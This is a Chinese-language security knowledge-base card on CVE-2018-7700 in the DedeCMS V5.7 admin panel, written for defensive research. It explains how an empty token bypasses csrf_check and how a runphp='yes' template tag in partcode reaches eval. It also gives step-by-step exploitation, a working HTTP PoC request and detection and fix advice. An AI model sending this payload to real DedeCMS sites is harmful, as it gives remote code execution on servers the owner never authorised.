---
id: web-php-rce-dedecms-tag-test-action-csrf-token-empty-runphp-rce
title: DedeCMS V5.7 后台 tag_test_action.php 模板测试注入：token 空串绕过 csrf_check + partcode 传 runphp='yes' 模板标签直接 eval（CVE-2018-7700）
type: scenario
domain: web
path: web/php/rce
technique: dedecms-tag-test-action-csrf-empty-token-runphp-template-eval
tags:
- php
- dedecms
- cms
- backend
- csrf-bypass
- template-injection
- runphp
- eval
- rce
- cve-2018-7700
cve:
- CVE-2018-7700
severity: high
confidence: high
affected_versions: DedeCMS V5.7
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1467
  verified_at: '2026-12-21T10:21:53+08:00'
  notes: 已对照原文与图01-14核对：tag_test_action.php 的 CheckPurview(temp_Test)、csrf_check、stripslashes(partcode)、SetTemplet(partcode,string)、Display 调用链，csrf_check 判断 !isset(token)||strcasecmp(token,_SESSION[token])!=0 而登录后会话 token 为 null、token= 空串绕过，LoadSource 写 tplcache 下 md5.inc、LoadTemplate/LoadCache、AssignSysTag 判断 runphp==yes 后 RunPHP 内 @eval 均与原文一致；CVE-2018-7700 与 DedeCMS V5.7 取自原文标题与正文；dedup 与两张既有 runphp 卡入口与触发条件不同，--force 新增理由成立。
url: /docs/web/php/rce/web-php-rce-dedecms-tag-test-action-csrf-token-empty-runphp-rce/
draft: false
kb_aliases:
- CVE-2018-7700
- DedeCMS 后台任意代码执行
- tag_test_action.php partcode
- csrf_check 绕过
- 模板测试 runphp eval
- token 空串绕过 CSRF
---

## 一句话结论

DedeCMS V5.7 后台模板测试接口 `/dede/tag_test_action.php` 的 `csrf_check()` 仅比较 `strcasecmp($token, $_SESSION['token'])`，而登录后并不生成 `$_SESSION['token']`（为 null）；请求带 `token=`（空字符串）即满足 `isset($token)` 且 `strcasecmp('', null)==0` 从而绕过 CSRF 校验，随后 `partcode` 参数被当作模板字符串送入 `PartView->SetTemplet($partcode, 'string')` → `DedeTagParse` → `RunPHP` 的 `@eval`，传入 `{dede:field name='source' runphp='yes'}phpinfo();{/dede:field}` 即可执行任意 PHP 代码（CVE-2018-7700）。

## 原理

- **入口**：`/dede/tag_test_action.php` 先 `CheckPurview('temp_Test')` 校验后台身份，再调用 `csrf_check()`；通过后 `$partcode = stripslashes($partcode)`，然后 `if($typeid>0) $pv = new PartView($typeid); else $pv = new PartView();`、`$pv->SetTemplet($partcode, "string");`、`$pv->Display();`。
- **csrf_check 绕过**：`dede/config.php` 的 `csrf_check()` 逻辑为 `if(!isset($token) || strcasecmp($token, $_SESSION['token']) != 0){ 提示 CSRF Token Check Failed; exit; }`。登录后 `$_SESSION['token']` 未生成（null），`strcasecmp('', null)` 把 null 当空串比较返回 0，而 `token=` 传空字符串使 `isset($token)` 为真——空 token 即通过。
- **partcode 模板字符串注入**：`SetTemplet($partcode,'string')` 在 `$stype=="string"` 分支调用 `$this->dtp->LoadSource($temp)`；`DedeTagParse::LoadSource` 把字符串写入 `DEDEDATA.'/tplcache/'.md5($str).'.inc'`（不存在时 `file_put_contents`）后 `LoadTemplate($filename)` 读入 `SourceString` 并 `LoadCache` 生成 CTags 缓存。
- **执行点**：`PartView::Display()` → `DedeTagParse::Display()` → `GetResult()` → `AssignSysTag()` 遍历 CTags，若 `$CTag->GetAtt('runphp')=="yes"` 则 `RunPHP($CTag,$i)`：取 `$refObj->GetInnerText()` 为 `$phpcode`，做少量 `'@me'` 等字符串替换后 `@eval($phpcode)`。因此 `partcode` 须符合 DedeCMS 模板标签格式，并带 `runphp='yes'`。
- **可执行性**：`temp_Test` 权限随后台管理员会话拥有；接口直接把请求参数当模板源码解析并 eval，无需先修改任何模板文件。

## 触发条件

- 目标为 DedeCMS V5.7，`/dede/tag_test_action.php` 可达，攻击者持有后台管理员会话。
- 登录后的会话中 `$_SESSION['token']` 为空（未生成）。
- 仅用于授权测试与防守研究。

## 利用步骤

1. 登录后台，取得会话 Cookie。
2. （对照）直接访问 `/dede/tag_test_action.php` 会被 `csrf_check()` 拦截，返回 CSRF Token Check Failed。
3. 构造请求：`?url=a&token=&partcode={dede:field name='source' runphp='yes'}phpinfo();{/dede:field}`，携带后台 Cookie。
4. 响应「模板代码: … 结果:」之后即为 phpinfo 输出；把标签内代码换成其他 PHP 语句即可执行任意代码。

## PoC

```http
GET /<dede_dir>/tag_test_action.php?url=a&token=&partcode={dede:field name='source' runphp='yes'}phpinfo();{/dede:field} HTTP/1.1
Host: <target>
Cookie: <后台管理员会话>
```

```text
# 响应「结果:」后为 phpinfo() 输出，表示模板标签内 PHP 代码已执行
# 标签内代码可替换为任意 PHP 语句（如写文件、执行命令）
```

## 变体与关联

- 同组件 runphp 路线：[[web-php-rce-dedecms-backend-template-runphp-eval-webshell]]（后台模板编辑 index.htm 写 runphp='yes' 并清空 cfg_disable_funs 后首页即 Webshell）、[[web-php-rce-dedecms-field-tag-runphp-stored-injection]]（会员模型字段串二阶注入触发 runphp）。本卡的特点是「模板测试」接口把请求参数直接当模板字符串解析，单请求即触发，且依赖 csrf_check 空 token 绕过。
- 该 `csrf_check()` 空 token 绕过影响其他后台写操作接口，可逐一排查其他调用 `csrf_check()` 的功能页。

## 检测与防御

- 检测：`/dede/tag_test_action.php` 请求带 `partcode=` 且含 `runphp`、`dede:field` 等标签；带 `token=` 空值访问后台接口；`DEDEDATA/tplcache/` 下新增 md5 命名的 `.inc` 缓存文件。
- 修复：重新实现 `csrf_check()`（登录时生成随机 session token 并用 `hash_equals` 严格比较，拒绝 null/空串相等的情况）；删除或限制 `tag_test_action.php` 这类模板测试入口仅开发调试可用；不要把请求参数直接作为模板源码解析执行。
